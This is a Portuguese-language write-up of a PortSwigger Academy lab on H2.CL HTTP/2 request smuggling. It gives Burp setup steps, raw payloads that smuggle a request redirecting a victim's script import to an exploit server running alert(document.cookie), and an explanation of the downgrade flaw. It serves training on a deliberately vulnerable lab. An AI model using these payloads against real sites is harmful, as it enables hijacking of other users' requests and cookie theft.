# Lab 12 — H2.CL request smuggling

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/request-smuggling/advanced/lab-h2-cl-request-smuggling  
**Categoria:** HTTP Request Smuggling

## Objetivo
Explorar H2.CL para fazer a vítima carregar JavaScript malicioso do exploit server, executando `alert(document.cookie)`.

## Vulnerabilidade
**H2.CL**: O front-end aceita um header `content-length: 0` injetado em uma requisição HTTP/2. Durante o downgrade para HTTP/1.1, usa `Content-Length: 0`. O back-end lê 0 bytes de corpo e considera a requisição completa. O restante do corpo (a requisição smugglada) fica no socket e é processada como próxima requisição — com as credenciais da vítima.

## Configuração do Burp Suite
- Protocolo: **HTTP/2** no Inspector (Request attributes)
- Adicione `content-length: 0` como header via Inspector
- Configure o exploit server da PortSwigger antes de enviar o payload

## Passos para resolver
1. Configure o exploit server:
   - Path: `/resources`
   - Response body: `alert(document.cookie)`
2. Configure o protocolo HTTP/2 no Burp Inspector
3. Adicione o header `content-length: 0`
4. Cole o payload abaixo
5. Envie repetidamente (a cada ~10 segundos)
6. A vítima simulada importa `/resources/js/tracking.js` periodicamente
7. Quando seu smuggled request coincidir com o timing da vítima, ela é redirecionada para seu exploit server
8. O `alert(document.cookie)` executa → lab resolvido

## Payload HTTP Raw

### Passo 1: Confirmar H2.CL
```
POST / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Content-Length: 0

SMUGGLED
```
Se uma em cada duas respostas for 404 → H2.CL confirmado.

### Passo 2: Payload de exploração (enviar repetidamente)
```
POST / HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Content-Length: 0

GET /resources HTTP/1.1
Host: SEU-EXPLOIT-SERVER.exploit-server.net
Content-Length: 5

x=1
```

## Por que funciona
1. **Front-end recebe POST HTTP/2** com `content-length: 0` (injetado pelo atacante)
2. **No downgrade → HTTP/1.1:** converte para `Content-Length: 0`
3. **Back-end (usa CL=0):** lê 0 bytes de corpo, considera a requisição external POST completa
4. O corpo restante — `GET /resources HTTP/1.1\r\nHost: exploit-server.net\r\nContent-Length: 5\r\n\r\nx=1` — fica no socket
5. **Próxima requisição da vítima:** o back-end prepend o GET smugglado
6. O back-end processa `GET /resources` com `Host: exploit-server.net` → emite `302 → exploit-server.net/resources`
7. O front-end associa esse redirect ao próximo recurso na fila da vítima (ex: `/resources/js/tracking.js`)
8. A vítima recebe o redirect → carrega `alert(document.cookie)` do exploit server

**O `Content-Length: 5` no payload smugglado** serve para absorver `x=1\r\n` e evitar que a requisição da vítima seja parcialmente consumida de forma errada.
